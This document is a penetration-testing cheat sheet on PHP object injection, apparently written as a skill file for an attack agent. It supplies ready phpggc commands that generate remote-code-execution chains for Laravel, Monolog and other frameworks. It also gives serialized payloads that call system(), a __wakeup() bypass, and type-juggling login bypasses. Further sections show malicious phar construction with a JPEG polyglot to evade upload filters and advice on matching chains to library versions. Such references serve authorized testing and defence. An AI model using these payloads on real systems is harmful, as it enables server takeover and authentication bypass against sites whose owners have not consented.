# Insecure Deserialization — PHP

Signature: `O:` (`4F 3A`) / base64 `Tz`; raw `a:`/`s:`/`i:`/`b:`/`O:` prefixes often visible unencoded;
stack traces naming `unserialize()`. PHP calls this **Object Injection**.

## POP chains via magic methods (phpggc)

Hunt PHP source for `unserialize()` and the magic methods that auto-fire during reconstruction —
`__wakeup()`, `__destruct()`, `__toString()`, `__call()`, `__get()`/`__set()`, `__invoke()`,
`__unserialize()`. Any class reachable at deserialization time with a "dangerous" magic method is a
**P**roperty-**O**riented **P**rogramming chain link. `phpggc` generates ready-made chains:
```bash
/opt/tools/phpggc/phpggc monolog/rce1 system 'id' -o /tmp/payload.txt
/opt/tools/phpggc/phpggc Laravel/RCE9 system 'id' -b          # -b base64-encodes for direct cookie/param use
/opt/tools/phpggc/phpggc Monolog/RCE2 system 'id' -p phar -o evil.phar   # -p phar wraps the chain in a phar (see below)
```
Frameworks covered: Laravel, Symfony, SwiftMailer, Monolog, SlimPHP, Doctrine, Guzzle. Manually, a
minimal object payload sets a property the target class uses unsafely:
```
O:18:"PHPObjectInjection":1:{s:6:"inject";s:16:"system('whoami')";}
```

## `__wakeup()` bypass (CVE-2016-7124)

If the only thing standing between you and RCE is a defensive `__wakeup()`, **skip it**: declaring an
object property count *larger than the real number of properties* makes PHP (< 5.6.25 / < 7.0.10) abort
`__wakeup()` while still constructing the object, so `__destruct()`/other gadgets still fire.
```
O:4:"Evil":2:{s:3:"cmd";s:2:"id";}     →     O:4:"Evil":3:{s:3:"cmd";s:2:"id";}   # count 3, only 1 prop
```

## Type-juggling auth bypass (no gadget)

`==` loose comparison: a boolean beats a string, so serialize the fields as `b:1`:
```
a:2:{s:8:"username";b:1;s:8:"password";b:1;}
```
Reference injection (`R:n`) points a property at an earlier object to bypass equality/logic checks:
```
O:13:"ObjectExample":2:{s:10:"secretCode";N;s:5:"guess";R:2;}
```

## Phar deserialization (no direct `unserialize()` call)

Any filesystem function touching an attacker-influenced path (`file_exists`, `getimagesize`,
`file_get_contents`, `is_dir`, `fopen`, …) deserializes a `.phar` file's **metadata** via the
`phar://` wrapper. A phar is: a **stub** (`<?php … __HALT_COMPILER();`), a manifest, file contents, and
an optional signature — the malicious object goes in `setMetadata()`:
```php
$p = new Phar("poc.phar"); $p->startBuffering();
$p->setStub("<?php __HALT_COMPILER(); ?>");
$p["x"] = "x"; $p->setMetadata($maliciousObject);   // POP-chain object
$p->stopBuffering();
```
**JPEG polyglot** to survive an image-upload filter — prepend JPEG magic bytes to the stub, upload as
an avatar, then trigger `phar://../uploads/avatar.jpg`:
```php
$p->setStub("\xff\xd8\xff\n<?php __HALT_COMPILER(); ?>");
```
(Same delivery mechanic as the `zip://` LFI→RCE chain in `web-injection-other`'s File Inclusion section.)

## Chain selection by framework version, Phar conditions, and `allowed_classes`

- **Inventory and fit**: `/opt/tools/phpggc/phpggc -l` lists all chains with framework, version range and type (RCE, file write, file read, SQLi, info); `phpggc -l <framework>` filters; `phpggc -i <chain>` prints usage and the version constraint. Chains are tied to library *versions*: `Laravel/RCE1…RCE22`, `Symfony/RCE1…`, `Monolog/RCE1…`, `Guzzle`, `Doctrine`, `Yii`, `CodeIgniter4`, `Drupal`, `Magento`, `WordPress` (plugin-specific). Get the dependency versions from `composer.lock`/`/vendor/composer/installed.json` (exposed webroots) or error pages, then pick the chain whose range includes them. When a chain does not fit, move to a chain from a lower-level library (Monolog, Guzzle, Doctrine) or a file-write/info chain, and report the version gap.
- **Wrappers and encodings**: `-b` base64, `-u` URL-encode, `-j` JSON-encode, `-s` soft URL-encode, `-f` fast-destruct (needed when the app exits before `__destruct`), `-w` wrapper function (apply `base64_encode(serialize(...))` for signed cookies), `-p phar|tar|zip` for Phar-family delivery. Check `phpggc --help` for the installed version's flags.
- **Safe proof**: choose a DNS/HTTP-canary or marker-writing chain in a lab; read-only, info and SQLi-type chains listed by `-l` carry lower risk than RCE chains.
- **Phar conditions**: from **PHP 8.0** Phar metadata is **no longer unserialized implicitly** by filesystem functions on `phar://` paths (it is unserialized only when `getMetadata()`/`Phar` methods read it), so the "any `file_exists`/`getimagesize` triggers it" route is a **PHP < 8.0** technique; on 8.x it needs an explicit Phar API call or another sink. Check `php -v` evidence first.
- **`allowed_classes`**: `unserialize($data, ['allowed_classes' => false])` (7.0+) turns objects into `__PHP_Incomplete_Class` and blocks POP chains; an allow-list that includes a class with a dangerous magic method re-opens them. `__unserialize()` replaces `__wakeup()` on 7.4+ for classes that define it.
- **Non-object bugs**: type-juggling, reference injection, and integer/float/length confusion are version- and app-specific and work without any gadget; a signed serialized cookie with a leaked key (`APP_KEY` in Laravel) turns this into the same RCE class: `skill_ref('web-config', 'framework-debug-php-java')` for key-exposure routes.
